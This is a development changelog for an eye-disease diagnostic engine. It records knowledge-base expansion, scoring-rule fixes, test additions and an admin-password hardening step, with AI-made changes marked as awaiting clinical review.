**Result:** all 818 reach the top 3 from their required findings, three
supporting ones and a fitting age; 800 rank first on their full
presentation. Six conditions are not suggested from their required finding
alone, by design, because that finding by itself is non-specific (for
example Optic Neuritis requires only reduced vision).

---

## 2026-12-15 — Clinic expansion: 394 → 818 conditions (KB 1.19.0)

**Why:** the founder asked for at least double the 394 conditions, because
394 is not enough for a hospital or clinic ("Increase it accordingly, and
properly").

**What changed:**
- 424 new conditions in `knowledge/expansion.js`, in 13 subspecialty batches
  (Batch 20A–20M): eyelids and tear drainage 41, orbit 27, cornea 37,
  conjunctiva and contact lenses 27, glaucoma 28, lens and after cataract
  surgery 27, uveitis and infection 34, sclera, iris and systemic 26, macula
  and inherited or drug-related retina 39, retinal vessels, periphery,
  tumours, children and trauma 40, optic nerve and pathway 31, eye movements,
  pupils and nystagmus 31, strabismus, binocular vision and refraction 36.
  66 are flagged urgent.
- Each new entry carries a `src` field with a PubMed PMID and citation read
  back from PubMed when it was written, and an About text in
  `knowledge/condition-info.js`. All are NEEDS_CLINICAL_REVIEW.
- About 260 new exam findings (`js/data-model.js`, mapped in
  `knowledge/finding-token-map.js`) and about 90 symptom and history chips,
  so each new condition can be recorded. New history tokens are context only
  (`js/engine-evidence.js`). Token registry regenerated.
- New gate `tests/kb-clinic-expansion.test.js`: at least 788 conditions, a
  PMID and citation on every new entry, the review flag at runtime, no
  duplicate names, no `young_age`, every domain grown.
- `js/data-model.js` line cap raised 1320 → 1760 in
  `tests/architecture.test.js`, with the reason written there.
- Full review list with sources and what to check first:
  `docs/CLINIC_EXPANSION_2026-12-15.md`.

**Behaviour of existing conditions:** every one of the 394 still ranks where
it did on its own presentation, and no urgent alert is lost. Five
presentations gain a real differential in their top 3: Cerebral Venous Sinus
Thrombosis in Papilledema and IIH (with an urgent alert), One-and-a-Half
Syndrome in INO, Painful Horner (carotid dissection) in Horner Syndrome, and
Consecutive Esotropia in Esotropia. Buried and cross-domain counts stay at 0.

**Kept rare on purpose:** the engine fires a partial-match urgent alert only
when the matched required finding is used by 5 conditions or fewer. Tokens
such as `sudden_vision_loss`, `vitreous_hemorrhage`, `lid_swelling_diffuse`,
`painless_lid_nodule`, `narrow_angle` and `age_over_50` were left out of new
entries where adding them would have silenced an existing alert (for example
Phacomorphic Angle Closure from Acute Angle Closure Crisis, and Arteritic
AION from occult GCA). A clinician may want some back; that needs a decision
on the alert threshold, listed in NEEDS_REVIEW.md.

**Not done:** no ICD-10 codes for the new entries (none guessed). Overlaps
between batches were merged (for example one Kawasaki, one Radiation
Retinopathy, one Optic Nerve Sheath Meningioma).

---

## 2026-12-15 — Age groups proposed for the 17 under-18-only conditions (KB 1.18.0)

**Decision:** the founder asked for an age group for each ("Set age groups").
The groups are Claude's proposals from general clinical knowledge, with no
citation checked, so every one stays NEEDS_CLINICAL_REVIEW. Not a clinical
sign-off.

**What changed:**
- `KB_AGE_BRACKET_PROPOSED` in knowledge/age-classification.js gives each of
  the 17 a group: 7 paediatric, 3 child or young adult, 2 young adult, 5 any
  age. Kept apart from the name-based `KB_AGE_BRACKET`, whose guard test still
  holds.
- Two new groups: `under_40_age` (the engine emits it below 40) and `any_age`
  (removes the age requirement). Both are on the Age Brackets screen.
- `applyAgeBracket` replaces arrays instead of editing them, so a change made
  from the review screen reaches the engine's evidence cache, and an any-age
  condition can be moved back onto a group.
- The review screen now lists suggested conditions too. Before, a suggestion
  removed `young_age` at load, so it vanished from the screen and could not
  be confirmed.
- `paediatric_age`, `young_adult_age` and `under_40_age` are now demographic
  tokens, like `young_age`, so age alone never counts as a clinical finding.
- The case simulator draws an age inside the new groups instead of the adult
  default.

**Correction:** the earlier entry said these 17 could never appear for an
adult. Most did appear, lower down; four did not. NEEDS_REVIEW.md is updated.

**Tests:** tests/age-brackets-proposed.test.js (12).

---

## 2026-12-15 — Full function and rule test; four exam findings now count (KB 1.17.0)

**Decision:** made by Claude under the founder's standing go-ahead ("Do
everything"). Not a clinical sign-off: the four changed entries' sign-offs go
stale and are the founder's to re-sign.

**What was tested:** every one of the 394 conditions run through the engine
on its own full picture (no crash; every urgent condition raises an urgent
alert; every contradiction lowers its score); every token in every condition
checked for a producer; all 1,290 functions inventoried for callers and tests;
the six Node stress suites; the eight browser journeys and three browser
stress checks, run on a jsdom stand-in because this machine has no Chromium
(no layout, CSS or canvas, so these prove behaviour and wiring, not pixels);
and mutation testing of the engine, storage and archive.

**What changed:**
- Four objective tests that no input could ever produce were the same sign
  as an existing exam finding under another spelling: Allergic Conjunctivitis
  `papillae_present` → `papillae`, Dry Eye Disease - Evaporative (MGD)
  `thick_meibum` → `meibum_quality_poor_thick_paste`, Chalazion
  `meibomian_blockage` → `meibomian_gland_plugging`, Bullous Keratopathy
  `epithelial_bullae` → `bullae_blisters`. Recording the finding now raises
  the condition (`tests/exam-finding-test-tokens.test.js`).
- Mutation testing found four engine changes that alter clinical output with
  the suite still green (a blank accommodation amplitude read as 0 D; the
  one-symptom confidence penalty; the Van Herick left-eye warning; duplicate
  tokens counting twice). Each is now pinned
  (`tests/engine-mutation-holes.test.js`, added to the mutation subset).
  Engine score with equivalent mutants excluded: 83% → 100%.
- Archive verification and the retention floor gained eight tests; archive
  mutation score 72% → 87%.
- Two tests that could pass with the feature broken were tightened
  (`engine-golden`: the no-medication-module case; `token-registry`: the
  stale-registry check).
- The frozen bound on unreachable supportive/contradicting tokens drops from
  70 to 0 (the count is already zero); a new bound freezes the 82 objective
  tests with no producer.

**Found, not changed (see NEEDS_REVIEW.md):** 17 conditions require the
deprecated under-18 age token, so they cannot appear for an adult at all
(MEWDS and Papillophlebitis included, whose usual patient is a young adult).

**Divergence:** none.

---

## 2026-12-14 — Panuveitis is no longer flagged urgent (KB 1.16.0)

**Decision:** the founder's ("No need to mark panuveitis as urgent").

**What:** Panuveitis loses `urgent: true` and moves from the `urgent` route to
the `anterior` route, beside the other uveitis entries. Its required findings,
supportive findings and tests are unchanged, so it ranks exactly as before
(pain + blur still names it at 60%); it simply no longer raises the urgent
banner. Its clinical sign-off goes stale. The curated-urgent count in
`tests/kb-structure.test.js` goes from 21 to 20.

**Divergence:** none.

---

## 2026-12-14 — The published default admin password must be replaced at the first sign-in (app 1.7.7)

**Decision:** made by Claude under the founder's standing go-ahead ("Do
everything"). The new password itself is the founder's to choose: nothing in
this change picks, types or stores one.

**What:**
- An admin sign-in that uses the published default now opens a required
  **Set a new admin password** step (`modalAdminForcePw`). It has no Cancel:
  the admin saves a password of their own (at least 8 characters, not the
  default) or signs out. This replaces the old alert, which could be dismissed.
- The default password is no longer printed anywhere in the repository
  (START-HERE, this changelog, both audit reports). The default itself is
  unchanged, so existing devices sign in exactly as before.
- `tests/auth-portability.test.js` now uses a test-only default by its hash,
  and pins the real hash constant so a typo cannot lock the founder out.
- New `tests/admin-force-password.test.js` (6 tests).

**Why:** a dismissable warning left any device on a password that anyone who
had read the docs could use.

**Divergence:** none. This is still a convenience lock on a device-local
gate; real authentication arrives with the backend.

## 2026-12-14 — Fuchs uveitis matches the SUN criteria; iris findings stop recording a past episode (KB 1.15.0)

**Decision:** made by Claude under the founder's standing go-ahead ("No need
to ask me"). Not a clinical sign-off.

**What changed:**
- Fuchs Heterochromic Uveitis required blur + chronic irritation. It now
  requires AC cells, with heterochromia and iris atrophy supportive and
  stellate KPs as the exam test (SUN 2021: unilateral anterior uveitis with
  heterochromia, or diffuse iris atrophy with stellate KPs).
- "Iris atrophy" and "Posterior synechiae" also recorded `recurrent_episode`.
  Both occur in a first episode or without one (Fuchs), and the extra token
  completed Sarcoid Uveitis (pain + past episode) on any eye with cells. They
  now record only their own signs, as "Transillumination defects" already does.
- Panuveitis listed `fundal_involvement`, which nothing records; it now lists
  `fundal_lesion` (the new retinochoroiditis finding).

**Measured (engine probe):** blur + cells + heterochromia, age 30: Fuchs 7th
18% → 2nd 64% (Panuveitis 1st, see below). Cells + iris atrophy + stellate
KPs: Fuchs not in the top 4 → 1st 73%. Herpetic picture (red, high IOP,
cells, iris atrophy, TIDs): Sarcoid Uveitis 2nd 71% → not listed; Herpetic AU
stays 1st. A red acute picture with 2+ cells: Fuchs 6th at 24%.

**Noted, not changed:** Panuveitis is urgent and names on pain + blur alone
(60%), so it leads many anterior uveitis pictures. Tightening it would change
an urgent banner, so it is left for the founder.

**Tests:** 3 appended to `tests/exam-findings-kp-chorioretinal.test.js`.

---

## 2026-12-14 — Exam findings for KPs and chorioretinal lesions; disc edema records `disc_edema` (app 1.7.6, KB 1.14.0)

**Decision:** made by Claude on the founder's "Do all three" (the open
questions left by the AI review). Not a clinical sign-off; entries stay
NEEDS_CLINICAL_REVIEW.

**What changed:**
- New Cornea findings: "Keratic precipitates — fine (non-granulomatous)",
  "— stellate (diffuse)" and "— mutton-fat (granulomatous)". Each records
  `keratic_precipitates` (already an exam test of acute anterior uveitis) plus
  its own type.
- Stellate KPs now count for Fuchs Heterochromic Uveitis and no longer for
  Herpetic Anterior Uveitis. The SUN 2021 criteria use diffuse iris atrophy
  with stellate KPs for Fuchs uveitis syndrome; the HSV and VZV criteria use
  sectoral iris atrophy, age and PCR, not KP shape.
- New Choroid findings: "Focal retinochoroiditis (active white lesion)"
  (records `fundal_lesion`, already a test of Posterior Uveitis) and
  "Chorioretinal scar (pigmented / atrophic)". Toxoplasma Retinochoroiditis
  counts both (SUN 2021: retinitis beside a chorioretinal scar).
- "Disc edema — unilateral" and "— bilateral" also record `disc_edema`, which
  nine conditions name (four require it). The two AION entries go back to
  `disc_edema` alone, since the finding now records it.

**Measured (engine probe, findings as the exam records them):** reduced vision
+ unilateral disc edema, age 30: nothing listed → Neuroretinitis 60%. Diabetes
+ bilateral disc edema: Diabetic Papillopathy now listed (62%). Bilateral disc
edema + headache, age 28: Papilledema and IIH 73% → 80%. Toxoplasma picture:
3rd 56% → 2nd 66%. Painful red eye with cells + fine KPs: acute AU stays 1st
(76% → 78%). Sudden loss + unilateral disc edema at 60: AION and GCA tied at
76%, both listed as before.

**Not changed, noted:** Fuchs still requires blur + chronic irritation, so
stellate KPs without heterochromia leave it low (20%); the mutton-fat type is
not yet tied to Sarcoid Uveitis, since the SUN sarcoid criteria rest on
systemic evidence.

**Tests:** `tests/exam-findings-kp-chorioretinal.test.js` (5);
`tests/ai-review-17.test.js` updated for the disc mapping.

---

## 2026-12-14 — AI review of the 17 changed entries (KB 1.13.0)

**Decision:** made by Claude under the founder's go-ahead of 2026-12-14 to
review the entries and make the fixes the review finds. This is an AI review,
**not a clinical sign-off**: every entry stays NEEDS_CLINICAL_REVIEW and no
sign-off was added. The full review is in NEEDS_REVIEW.md.

**What changed:**
- Exam tokens that no finding records were replaced with the tokens the exam
  map emits: HZO (Corneal) `corneal_involvement` → `punctate_staining_spk`;
  Lens-induced Uveitis `hypermature_lens` → `morgagnian_cataract`; Microbial
  Keratitis `anterior_chamber_reaction` → `cells_present`; Corneal Ulcer drops
  `fluorescein_positive` (`epithelial_defect` already covers it); Corneal Edema
  `stromal_swelling` → `bullae_blisters`.
- "Disc edema — unilateral" emits `disc_edema_unilateral`, not `disc_edema`,
  so neither AION entry counted it. Both now list it, so the pair stays
  balanced.
- Diabetic Retinopathy counts hard exudates and cotton wool spots.
- Aniridia: `older_age` and `redness` removed from contradictions (lifelong
  condition; aniridia-related keratopathy can make the eye red).
- Chronic CSC: `stress_history` moved from required to supportive (steroid use
  is the larger risk factor); `subretinal_fluid` added as an exam test.
- Punctal Stenosis: duplicate `watering` removed from supportive.

**Measured (engine probe):** sudden loss + unilateral disc edema, age 60:
AION 1st 76%, GCA 2nd 68% (was CRAO and AION tied at 68%, GCA 60%). With
headache and jaw claudication, age 72: GCA 1st 80% (was 73%). Distortion +
steroid use + recurrence: Chronic CSC 1st 75% (was not listed). AMD, ERM and
macular hole pictures keep their leader; Chronic CSC joins lower down. Adult
aniridia with redness: 34% → 62%. DR with hard exudates and cotton wool spots:
55% → 78%. Lens-induced Uveitis now 1st on its own picture (70%, was 2nd).

**Not changed, noted for the founder:** Herpetic AU `stellate_KPs` and
Posterior Uveitis `fundal_lesion` have no exam finding yet; no ESR/CRP token
for GCA; whether "Disc edema — unilateral" should also emit `disc_edema` for
the other disc conditions.

**Tests:** `tests/ai-review-17.test.js` (6).

---

## 2026-12-14 — GCA age 50: sources checked and proposed (docs only)

The two sources for `age_gca_min` were checked in PubMed and the proposed
`src` text added to NEEDS_REVIEW. The code is unchanged: `src` stays empty and
the row UNVERIFIED until the founder signs it off, as the threshold tests
require.

---

## 2026-12-14 — "Transillumination defects" no longer records a past episode (KB 1.12.0)

**Decision:** made by Claude under the founder's go-ahead of 2026-12-14 to
decide the remaining review items. Not a clinical sign-off.

**What changed:** the exam finding "Transillumination defects" emitted
`recurrent_episode` as well as `transillumination_defects`. TIDs also come from
pigment dispersion and albinism, where there was no episode, and the extra
token completed Sarcoid Uveitis's required findings (pain + past episode). It
now emits `transillumination_defects` only.

**Measured (engine probe):** pain + TIDs: Sarcoid Uveitis 54% → not listed.
Painful red photophobic eye + TIDs: Sarcoid (was 2nd, 68%) no longer listed;
Herpetic Anterior Uveitis 71% → 62%, 2nd behind acute anterior uveitis at 63%
(its 71% came from the past-episode token, not from the TIDs). Albinism picture:
Ocular Albinism 71% → 75%.

**Considered and not taken:** adding `redness` to Herpetic AU would put it 1st
with TIDs (76%) but also tie it with acute anterior uveitis on any painful red
eye without TIDs and sort it first there. Adding TIDs to its supportive list
does nothing, because a finding already listed as an exam test counts once.

**Tests:** 1 appended to `tests/thin-definitions.test.js`.

---

## 2026-12-14 — DR and CRVO count the haemorrhages recorded on exam (KB 1.11.0)

**Decision:** made under the founder's go-ahead of 2026-12-14 to settle the
remaining review fixes without asking each time.

**What changed:** Diabetic Retinopathy and CRVO listed the exam token
`hemorrhages`, which no exam finding produces, so recording haemorrhages never
counted for either. DR now lists `dot_blot_hemorrhages` and CRVO
`flame_hemorrhages`, the tokens the findings "Dot-blot hemorrhages" and "Flame
hemorrhages" emit.

**Measured (engine probe):** diabetes + blur + dot-blot haemorrhages: DR 68% →
76%; with microaneurysms too, 76% → 78%. CRVO's own picture unchanged at 77%
(flame haemorrhages were already required). Dot-blot haemorrhages without a
diabetes history still list nothing.

**Considered and not changed:** the finding "Transillumination defects" also
emits `recurrent_episode`. Dropping it removed a spurious Sarcoid Uveitis on
pain + TIDs, but on a painful red eye with TIDs it moved Herpetic Anterior
Uveitis from 1st to 2nd behind acute anterior uveitis. Left for the founder
(NEEDS_REVIEW).

**Tests:** 1 appended to `tests/thin-definitions.test.js`.

---

## 2026-12-14 — Exclusions name exact conditions; dead entry removed (KB 1.10.0)

**Decision:** made under the founder's go-ahead of 2026-12-14 to settle the
remaining review fixes without asking each time. Clinical sign-off still open
(NEEDS_REVIEW, "Exclusion rules delete by name fragment").

**What changed:**
1. **Allergic Conjunctivitis:** exclusions `uveitis`, `keratitis` (fragments
   reaching 16 uveitis and 14 keratitis entries) → `anterior_uveitis_acute`,
   `anterior_uveitis_chronic_recurrent`, `hla_b27_associated_uveitis`.
   Herpetic anterior uveitis is left out on purpose so an allergic picture
   never pushes it down. No keratitis is named: allergic eye disease can itself
   cause keratitis.
2. **Dry Eye (MGD):** the dead exclusion `acute_keratitis` (matched no
   condition) is removed. kb-audit now reports 17 of 17 rules resolving and no
   hard-invariant violations.

**Measured (sweep of every exclusion pair, each source's own picture plus each
required finding of each target):** demotions 10 → 0. The 10 were all
Allergic Conjunctivitis demoting Syphilitic Uveitis (3), Multifocal
Choroiditis & Panuveitis (4), Fuchs Heterochromic Uveitis (1) and Filamentary
Keratitis (2). No other exclusion fires on these pictures, before or after.

**Tests:** 3 appended to `tests/engine-exclusions.test.js` (spared targets,
anterior uveitis still demoted, no exclusion that matches nothing).

---

## 2026-12-14 — Thin definitions, second round: four fixes (KB 1.9.0)

**Decision (founder, 2026-12-14):** all four fixes, keep angle closure.

**What changed:**
1. **Herpetic Anterior Uveitis:** required `pain` → `pain` + `photophobia`,
   like the other anterior uveitis entries; supportive now `reduced_corneal_
   sensation`, `high_iop`, `iris_atrophy`, `recurrent_episode`. AC cells were
   not added as supportive: every anterior uveitis entry would then share
   them and the engine would stop suggesting AC cells as the next check.
2. **Posterior Uveitis:** required `blur` → `vitreous_cells`; `blur` supportive.
3. **CRVO:** required `blur` → `dilated_tortuous_veins` + `flame_hemorrhages`;
   `blur` supportive.
4. **Corneal Edema:** required `blur` → `corneal_edema`; `blur` supportive.
5. **Acute Angle Closure Crisis:** unchanged on severe pain alone (urgent;
   `normal_iop` already counts against it).

**Measured (engine probe):** pain alone and blur alone now list nothing (were
Herpetic AU 60%; Posterior Uveitis, CRVO and Corneal Edema at 30%). Own
pictures: Herpetic AU 1st 79%, Posterior Uveitis 2nd 73% (behind Intermediate
Uveitis), CRVO 1st 78%, Corneal Edema 1st 75%. On angle closure Corneal Edema
now comes 2nd (54%), which matches the oedema present.

**Test changed:** `tests/engine-next-tests.test.js` "entering a suggested
finding refines the loop" now measures the leader's separation from rivals the
finding does not confirm. With Herpetic AU no longer second, the runner-up is
another uveitis entry that AC cells also confirm, so the plain top-two gap
narrowed (0.143 → 0.134) while the leader rose (68% → 76%). New cases appended
to `tests/thin-definitions.test.js` (5).

---

## 2026-12-14 — No second urgent banner for a condition with findings against it (app 1.7.5)

**Decision (founder, 2026-12-14):** Oct 27 review follow-up, keratitis banners
on angle closure: fix them.

**Cause:** Microbial Keratitis and Corneal Ulcer each require only severe pain.
On an angle-closure picture that one finding completes their required set, so
each cleared the banner floor (match 16, or 30 without gonioscopy) and raised
its own "urgent condition" banner beside the real emergency. Their
contradictions (very high IOP, narrow angle) lowered the score but did not
stop the banner.

**What changed:** in the automatic banner pass, a condition with at least one
recorded finding against it is skipped when a higher-scoring urgent condition
already has a banner in the same run (`derivedBannerRedundant` in
`js/engine-evidence.js`; one-line call in `js/engine.js`). With no higher
banner it still raises its own. The condition stays listed, marked urgent,
with what is against it. Hand-written red flags are unchanged.

**Measured:** angle closure (textbook and without gonioscopy) keeps only the
angle-closure banners; contact lens keratitis keeps all its keratitis banners.
Across every condition's own picture (required + supportive findings, age 50),
automatic banners go from 317 to 307 and all 59 urgent conditions still raise
their own. The 10 removed: Microbial Keratitis and Corneal Ulcer on the two
angle-closure pictures; transient CRAO (amaurosis fugax) on the Ocular
Ischemic Syndrome, Hollenhorst plaque and two GCA pictures; Ocular Ischemic
Syndrome on Susac; wet AMD on optic disc coloboma.

**Tests:** `tests/redundant-banner.test.js` (5).

---

## 2026-12-14 — Founder confirms the urgent banner rule and exclusion demotion (docs only)

**Decision (founder, 2026-12-14):** confirm both option (c) changes made in the
2026-10-27 engine audit: the automatic "urgent condition in the differential"
banner needs every required finding (distinctive-finding exception kept), and
an exclusion demotes its target (×0.5) instead of removing it.

**What changed:** `NEEDS_REVIEW.md` marks both items confirmed. No code or
knowledge-base change; versions unchanged. Exclusion option (b), naming exact
conditions instead of name fragments, stays open.

---

## 2026-12-14 — Three look-alike pairs separated by new exam findings (app 1.7.4, KB 1.8.0)

**Decision (founder, 2026-12-14):** Oct 27 review, pairs the engine cannot
separate: add all three findings.

**What changed:**
1. **Punctal Stenosis:** required `watering` + `older_age` → `watering` +
   `punctal_stenosis`; `older_age` moves to supportive. New Lids & Adnexa
   finding "Punctal stenosis (narrowed / closed punctum)".
2. **Aniridia:** required `photophobia` + `transillumination_defects` →
   `photophobia` + `iris_hypoplasia`; `transillumination_defects` moves to
   supportive. New Iris finding "Iris hypoplasia (aniridia)".
3. **Anterior Polar Cataract:** required `gradual_blur` + `family_history` →
   `anterior_polar_opacity`; both move to supportive. New Lens finding
   "Anterior polar opacity".

**Why:** each condition's definition was nearly identical to its partner's,
so on its own full picture it came second (or tied). A finding the partner
does not need lets the engine tell them apart.

**Measured (engine probe):**
- Watering at 70: Punctal Stenosis no longer listed (was 2nd at 30%).
  Watering with a narrowed punctum: Punctal Stenosis 1st at 68% (was 2nd).
- Albinism picture at 8: Ocular Albinism 1st at 75%, Aniridia no longer tied
  with it. Photophobia with iris hypoplasia: Aniridia 1st at 73% (was not
  listed). Photophobia with transillumination defects alone now lists
  nothing (was Aniridia 68%).
- Gradual blur with family history at 30: Anterior Polar Cataract no longer
  listed (was tied 1st at 60%). Anterior polar opacity at 5: Anterior Polar
  Cataract 1st at 68% (was not listed).

**Tests:** `tests/look-alike-pairs.test.js` (7). Token registry regenerated.

**Sign-off:** the three changed entries need the founder's re-signature.

---

## 2026-12-14 — One symptom no longer names a specific diagnosis: five fixes (app 1.7.3, KB 1.7.0)

**Decision (founder, 2026-12-14):** Oct 27 review, thin definitions: all five
fixes.

**What changed:**
1. **Traumatic Iritis:** required `pain` → `pain` + `recent_eye_trauma`
   (the "Recent blow / injury to the eye" symptom).
2. **Diabetic Retinopathy:** required `blur` → `diabetes_history`; `blur`
   moves to supportive. DR is often symptom-free until late (AAO Diabetic
   Retinopathy PPP, Flaxel CJ et al. Ophthalmology 2020;127(1):P66–P145,
   doi:10.1016/j.ophtha.2019.09.025).
3. **Herpes Zoster Ophthalmicus (Corneal):** required `pain_severe` →
   `pain_severe` + `dermatomal_rash`. The rash token had no way to be
   recorded, so a new Lids & Adnexa finding, **"Zoster rash (forehead / V1
   dermatome)"**, now produces it.
4. **Lens-induced Uveitis:** required `pain` → `pain` + `white_cataract`.
   `hypermature_lens` (the review's wording) cannot be recorded; the
   "White cataract" and "Hypermature / Morgagnian cataract" findings both
   produce `white_cataract`.
5. **Microbial Keratitis, Corneal Ulcer:** `very_high_iop` and `narrow_angle`
   added as contradictions. Required findings are unchanged, so both still
   appear before slit-lamp findings are entered.

| Case | Before | After |
|---|---|---|
| Pain alone, age 30 | Traumatic Iritis, Lens-induced, Herpetic AU at 60% | Herpetic AU 60% only |
| Pain + recent trauma | Traumatic Iritis 62% | **68%, first** |
| Blur alone, age 50 | DR among four at 30% | DR not listed |
| Diabetes + microaneurysms + haemorrhages | not listed | **DR first, 70%** |
| Textbook angle closure | HZO 57%, MK 54%, CU 54% | HZO gone; MK and CU 16% |
| Severe pain + contact lens, age 25 | MK and CU 75%, first | unchanged |

**Not changed, worth knowing:** on the textbook angle closure the derived
"urgent condition in the differential" banners for Microbial Keratitis and
Corneal Ulcer still fire, because that rule looks at required findings, not
contradictions. Herpetic Anterior Uveitis still lists on pain alone (not one
of the five). Both are open for the founder.

Tests: `tests/thin-definitions.test.js` (7 tests). The six entries' sign-offs
go stale because their content changed.

---

## 2026-12-14 — Older age no longer counts against chronic CSC or acute hydrops (app 1.7.2, KB 1.6.0)

**Decision (founder, 2026-12-14):** Oct 27 review, age item part 2: stop the
age penalty for both.

**Why:** both entries listed `older_age` (60+) as a contradiction, which cuts
a score by 45%. Chronic CSC is common, and more often chronic and diffuse, in
patients over 50 (Spaide RF et al. Ophthalmology 1996;103(12):2070–2079,
doi:10.1016/s0161-6420(96)30386-2), and hydrops does occur in older patients
with ectasia; younger onset is a risk factor, not older age an exclusion.

**What changed:** `older_age` removed from the `con` list of both entries.
It was not added as supportive. No other condition changed.

| Case | Before | After |
|---|---|---|
| Chronic CSC own picture, age 45 | 1st, 75% | 1st, 75% (unchanged) |
| Same, age 60 or 70 | 8th, 41% | **1st, 75%** |
| Acute hydrops own picture, age 30 | 1st, 77% | 1st, 77% (unchanged) |
| Same, age 65 | not listed | **1st, 77%** |

Tests: `tests/older-age-penalty.test.js` (6 tests). Both entries' sign-offs go
stale because their content changed.

---

## 2026-12-14 — GCA age floor: 50, for the two GCA entries only (app 1.7.1, KB 1.5.0)

**Decision (founder, 2026-12-14):** from the October 27 review's age item,
option (a): a separate age-50 rule for giant cell arteritis only.

**Why:** Giant Cell Arteritis (Arteritic AION) *required* `older_age`, which
fires at 60. A 55-year-old with sudden vision loss, headache, jaw claudication
and scalp tenderness ranked it 4th at 20%; with sudden vision loss and
headache only, 4th at 17%. The ACR 1990 and 2022 ACR/EULAR classification
criteria both use age 50 as the floor (references in NEEDS_REVIEW.md).

**What changed:**
- New threshold `age_gca_min` (50, UNVERIFIED, `src` empty until the founder
  reads the sources) and new token `age_over_50` in the age brackets.
- Arteritic AION: required `older_age` → `age_over_50`. Occult / Systemic:
  supportive `older_age` → `age_over_50`.
- `age_over_50` is context only, like the other age tokens (it never counts
  as evidence on its own), and the simulator gives GCA vignettes an age of 55
  or over.
- `older_age` is **not** changed, so none of the other conditions that use it
  move.

| Case | Before | After |
|---|---|---|
| Classic GCA picture, age 55 | Arteritic 4th, 20% | **1st, 75%** |
| Sudden vision loss + headache, age 55 | Arteritic 4th, 17% | **1st, 68%** |
| Same, age 45 | 4th, 17% | 4th, 17% (unchanged) |
| Classic picture, age 65 | 1st, 75% | 1st, 75% (unchanged) |

Tests: `tests/gca-age.test.js` (5 tests). Full suite 1,479 pass. The two GCA
entries' sign-offs go stale because their content changed.

---

## 2026-10-27 — Engine audit: rules that clashed, suppressed the right diagnosis, or fired without support

**Reported:** "some logics are clashing, resulting in suppression and misfiring
of improper diagnoses." Confirmed and measured. Every rule in the scoring
pipeline was run against the knowledge base's own definitions: each
condition's own required + supportive findings should put that condition
first. No clinical claim is made by these checks. The ground truth is the KB
you sign off. Each fix below was measured before and after. Each has a test
that **fails on the engine as it stood before** (`tests/engine-consistency.test.js`,
17 tests; `tests/engine-exclusions.test.js`, rewritten).

| Measure | Before | After |
|---|---|---|
| A condition's own full presentation ranks it **first** | 367 / 394 | **391 / 394** |
| Required findings alone rank it first | 243 / 394 | **321 / 394** |
| Wrong alternatives shown at ≥ 60% per textbook presentation | 4.45 | **1.89** |
| Two problems at once: the condition the other's findings argue against is still listed | 157 / 621 | **595 / 621** |
| Safety-gated condition (e.g. Retinal Detachment) cut from the list when flashes + floaters are added to any presentation | 380 / 394 | **0 / 394** |
| Two conditions with an exclusion rule between them, both fully presented: one disappears | 18 / 40 | **0 / 40** |

### What was clashing, and what changed
1. **A finding counted twice.** 99 conditions list the same finding as both
   required and supportive (Epiphora: "watering"). It earned both credits, so
   those conditions beat neighbours on a finding both had. Each finding now
   counts once, in its strongest class.
2. **Exclusions deleted by name fragment.** "Allergic Conjunctivitis"
   excluding "uveitis" removed **all 14 uveitis entries**. A fully presented
   fourth-nerve palsy (0.81) vanished because Convergence Insufficiency scored
   0.5. Exclusions now **demote (×0.5) and label** ("less likely given …").
   They never remove. Only a better-supported condition can demote another.
   A condition with every required finding present, or any urgent one, is
   never demoted. *(Your option (c) from NEEDS_REVIEW, now done.)*
3. **"Reduced vision" alone created three diagnoses.** It is listed by 212 of
   394 conditions. It was the only required finding of Optic Atrophy, Cortical
   Visual Impairment and Optic Neuritis, so any patient with reduced vision
   got all three. A 70-year-old with gradual blur and glare got "Optic Atrophy
   60%". A finding that most of the KB lists now behaves like age or history:
   it supports a diagnosis but cannot create one by itself.
4. **A diagnosis didn't have to explain the findings.** On a chemical splash,
   four conditions sat within 3–5 points of Chemical Eye Burn, though none of
   them explained the splash. The score now weighs how many recorded findings
   a condition accounts for (shown as "Explains 4 of 5 findings"). A finding
   is what you **entered**: IOP 52 counts as one, not as "high" and "very
   high" separately.
5. **The urgent tie-break overrode the evidence.** A +0.08 sort bonus put
   Retinal Detachment (0.78) above a fully presented Hemiretinal Vein
   Occlusion (0.85). It is now +0.02: enough to order genuinely close
   candidates, too small to outrank a better match. Equal scores are now
   broken by evidence (fewer required findings missing, then more findings
   matched), not by position in the file. Amblyopia (Refractive) used to take
   first place on Anisometropic Amblyopia's own picture at an exact tie. This
   decides 25 required-findings-only cases. (Optic Neuritis no longer edges out
   LHON on LHON's own picture: that was the double count in item 1.)
6. **Urgent banners for half-matched conditions.** Floaters + reduced vision
   in a non-diabetic raised a Proliferative Diabetic Retinopathy banner, and
   three common symptoms raised seven keratitis banners. The automatic "urgent
   condition in the differential" banner now needs every required finding
   present. The one exception is a present finding that is **distinctive**
   (listed by ≤ 5 conditions): a high-speed particle injury still raises the
   Intraocular Foreign Body banner before pain is recorded. **The hand-written
   red flags (RAPD, flashes + floaters, IOP > 40, hypopyon, …) are untouched
   and still always fire.** *(Your option (c), now done, with that one
   exception.)*
7. **Two problems at once suppressed each other.** Allergic conjunctivitis
   lists photophobia against it, and uveitis lists itching. In a patient with
   both, each was cut to 55% by the other's findings. Traumatic Iritis, whose
   only required finding is "pain", then **led the list with no trauma
   recorded**. A contradicting finding is now set aside, and named ("not
   counted against (separate problem): itching — explained by Allergic
   Conjunctivitis"), only when:
   - another condition that explains it has all its required findings, and
   - **each** of the two explains at least two findings the other cannot.

   "Itchy, red, painful, light-sensitive eye" is still one picture, so the
   itch still counts against uveitis. Age, onset, laterality and normal
   results are never set aside.
8. **The list limit cut safety-gated conditions.** Flashes + floaters always
   put Retinal Detachment on the list, but the cut to 8 entries then removed
   it from 380 of 394 presentations. (The red-flag *banner* always fired.)
   A gated condition now takes the place of the lowest-scoring ungated entry,
   in the engine and in the panel's 6 rows.
9. **A sub-threshold guess filled an empty list.** "Headache" alone led with
   "Terson Syndrome 7%", which the flow map labelled *not in the
   differential*. Nothing below the display floor is promoted now. The panel
   says "No condition is supported strongly enough by the findings so far".
10. **"Retinal Detachment 0%".** A condition listed only by a safety rule
    shows **"safety"** instead of a match score that looked like the engine
    contradicting itself.

### Divergence from ARCHITECTURE.md
§6 stages 7–8 described scoring that no longer existed (+3/+1/−3 points, a
×1.3 gated boost). They are rewritten to match the code, with the new stage
7b. The evidence rules (what counts as a finding, distinctiveness, the
second-problem rule) live in `js/engine-evidence.js`. `engine.js` keeps the
pipeline.

### Tried and rejected (measured)
- **Weighting every finding by its rarity.** A small gain, but it lowered the
  correct condition's score across the board. One variant put Optic Neuritis
  above Retinal Tear on flashes + floaters + RAPD.
- **Treating a blank age as "not young".** It would let a missing entry argue
  against a diagnosis.

